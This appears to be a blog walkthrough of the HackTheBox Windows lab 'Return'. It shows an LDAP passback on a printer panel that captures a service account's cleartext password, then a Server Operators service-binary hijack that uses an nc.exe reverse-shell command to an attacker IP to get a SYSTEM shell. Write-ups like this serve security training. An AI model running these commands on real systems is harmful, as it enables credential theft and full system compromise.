---
title: "Hackthebox Return Walkthrough"
description: "Hackthebox Return Walkthrough"
date: 2026-11-21 16:49:11 +0530
categories: [Walkthrough]
tags: [hackthebox,Return,Walkthrough,Windows]
image :
    path : /assets/img/return/banner.png
---

- Return is a Windows Easy Level Machine . a printer admin panel lets me set the LDAP server to my own box , so i capture the service account's cleartext password , and since that account is in Server Operators i reconfigure a service binary to run a reverse shell as SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows a DC for `return.local` hosting an "HTB Printer Admin Panel" on IIS , plus WinRM .

```
$ nmap -sC -sV -p- 10.129.13.44 --min-rate=5000 -oN return.nmap

80/tcp   open  http  Microsoft IIS 10.0 ( HTB Printer Admin Panel )
5985/tcp open  http  WinRM
```

- the settings page has an LDAP server field with the printer's stored credentials . the panel will connect to whatever host i point it at .

![](/assets/img/return/20251210214249.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i change the LDAP server to my IP and start a listener . when the panel tests the connection , it sends the service account's password to me in cleartext .

```
$ sudo responder -I tun0
[LDAP] Cleartext Username : return\svc-printer
[LDAP] Cleartext Password : 1edFg43012!!
```

- those creds work over WinRM for a shell as svc-printer and user.txt .

```
$ evil-winrm -i 10.129.13.44 -u 'svc-printer' -p '1edFg43012!!'
*Evil-WinRM* PS C:\Users\svc-printer\desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- svc-printer is a member of `Server Operators` , which can reconfigure and restart Windows services . so i point an existing service's binary path at a netcat reverse shell and restart it .

```
*Evil-WinRM* PS C:\Users\svc-printer\desktop> net user svc-printer
    Local Group Memberships  *Print Operators *Remote Management Use *Server Operators
```

```
sc.exe config VMTools binPath="C:\Users\svc-printer\desktop\nc.exe -e cmd.exe 10.10.14.9 1234"
Stop-Service VMTools ; Start-Service VMTools
```

- the service runs as SYSTEM , so my listener catches a SYSTEM shell and i read root.txt .

```
C:\Windows\system32>whoami
nt authority\system
C:\Users\Administrator\Desktop>type root.txt
```

- Return done . an LDAP passback in the printer panel to capture svc-printer's cleartext password , then a Server Operators service-binary hijack for a SYSTEM shell .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
